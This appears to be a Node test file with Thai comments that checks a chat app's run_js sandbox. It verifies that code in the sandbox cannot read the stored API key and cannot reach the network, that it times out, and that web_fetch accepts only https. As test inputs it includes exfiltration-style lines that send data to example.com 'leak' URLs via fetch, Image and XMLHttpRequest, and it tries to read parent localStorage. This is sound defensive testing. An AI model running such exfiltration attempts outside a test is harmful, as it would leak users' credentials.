/* run_js ทำงานใน iframe sandbox: อ่าน localStorage ของแอปไม่ได้, ต่อเครือข่ายไม่ได้, หมดเวลาแล้วจบ,
 * web_fetch รับเฉพาะ https. รัน: node tools/test/run-js-sandbox-test.js */
const H = require('./harness.js');
const sleep = ms => new Promise(r => setTimeout(r, ms));
let pass = 0, fail = 0;
function ok(c, n) { if (c) pass++; else { fail++; console.log('  FAIL: ' + n); } }

(async () => {
  console.log('== run_js: sandbox, ไม่มี storage, ไม่มีเครือข่าย, หมดเวลา, web_fetch เฉพาะ https');
  const h = await H.start();
  const P = h.page;
  const errors = [];
  P.on('pageerror', e => errors.push(String(e).slice(0, 160)));
  const external = [];
  await P.route(/^https?:\/\/(?!127\.0\.0\.1|localhost)/, r => { if (r.request().frame().parentFrame()) external.push(r.request().url()); r.abort(); });
  await P.goto(h.base + '/chat.html', { waitUntil: 'load' });
  await sleep(1500);
  await P.evaluate(() => localStorage.setItem('nino-config-v3', JSON.stringify({ apiKey: 'SECRET-TEST-KEY-9999', provider: 'gemini' })));

  const run = (code) => P.evaluate((c) => dispatchTool({ name: 'run_js', args: { code: c } }), code);

  // 1) ทำงานปกติ
  const r1 = await run('console.log("hello"); return 1 + 2;');
  ok(r1.ok === true && /hello/.test(r1.result) && /RETURN:3/.test(r1.result), 'normal code returns console output and return value: ' + JSON.stringify(r1).slice(0, 160));

  // 2) อ่าน localStorage ของแอปไม่ได้
  const r2 = await run('try { return "READ:" + localStorage.getItem("nino-config-v3"); } catch (e) { return "BLOCKED:" + e.name; }');
  ok(r2.ok === true && !/SECRET-TEST-KEY/.test(JSON.stringify(r2)), 'app localStorage (API key) is not readable from run_js: ' + JSON.stringify(r2).slice(0, 160));
  const r2b = await run('try { return "PARENT:" + (parent.localStorage ? parent.localStorage.getItem("nino-config-v3") : "none"); } catch (e) { return "BLOCKED:" + e.name; }');
  ok(!/SECRET-TEST-KEY/.test(JSON.stringify(r2b)), 'parent.localStorage is not readable: ' + JSON.stringify(r2b).slice(0, 160));

  // 3) ต่อเครือข่ายไม่ได้ (ต้องไม่มีคำขอออกไปถึงโฮสต์ภายนอกแม้แต่ครั้งเดียว)
  await run('fetch("https://example.com/leak?k=1"); new Image().src = "https://example.com/leak2"; return "sent";');
  await run('var x = new XMLHttpRequest(); x.open("GET", "https://example.com/leak3"); x.send(); return "sent";');
  await sleep(800);
  ok(external.length === 0, 'no external network request from run_js: ' + external.join(' ').slice(0, 200));

  // 4) หมดเวลาแล้วจบ (ไม่ค้าง)
  const t0 = Date.now();
  const r4 = await P.evaluate(() => dispatchTool({ name: 'run_js', args: { code: 'for (;;) {}' } }));
  const dt = Date.now() - t0;
  ok(r4.ok === false && /timeout/.test(String(r4.error)) && dt < 6000, 'hanging code times out: ' + JSON.stringify(r4) + ' in ' + dt + 'ms');

  // 5) iframe ถูกลบหลังรันเสร็จ
  ok(await P.evaluate(() => document.querySelectorAll('iframe[sandbox]').length === 0), 'sandbox iframe is removed after run');

  // 6) web_fetch รับเฉพาะ https
  const r6 = await P.evaluate(() => dispatchTool({ name: 'web_fetch', args: { url: 'http://example.com/' } }));
  ok(r6.ok === false && /invalid url/.test(String(r6.error)), 'web_fetch refuses http:// URLs: ' + JSON.stringify(r6).slice(0, 120));
  ok(!external.some(u => /^http:/.test(u)), 'no http request left the app');

  ok(errors.length === 0, 'no page errors: ' + errors.slice(0, 2).join(' | '));
  console.log('  ผ่าน ' + pass + ' ไม่ผ่าน ' + fail);
  await h.close();
  if (fail) { console.log('run-js-sandbox: FAILED'); process.exit(1); }
  console.log('run-js-sandbox: all ' + pass + ' passed');
})().catch(async (e) => { console.error(e); process.exit(1); });
